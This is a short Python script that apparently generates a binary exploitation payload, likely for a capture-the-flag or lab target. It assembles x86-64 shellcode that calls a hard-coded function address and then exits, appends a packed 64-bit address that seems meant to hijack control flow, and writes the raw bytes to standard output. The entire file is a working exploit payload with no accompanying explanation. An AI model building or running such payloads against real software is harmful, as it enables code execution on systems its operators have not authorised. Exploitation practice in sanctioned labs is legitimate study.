import struct
import sys

shellcode = (
    b"\xbf\x04\x00\x00\x00"
    b"\x48\xb8\x87\x1a\x40\x00\x00\x00\x00\x00"
    b"\xff\xd0"
    b"\x31\xff\x6a\x3c\x58\x0f\x05"
)

payload = shellcode + struct.pack("<Q", 0x721000800FD0)

sys.stdout.buffer.write(payload)
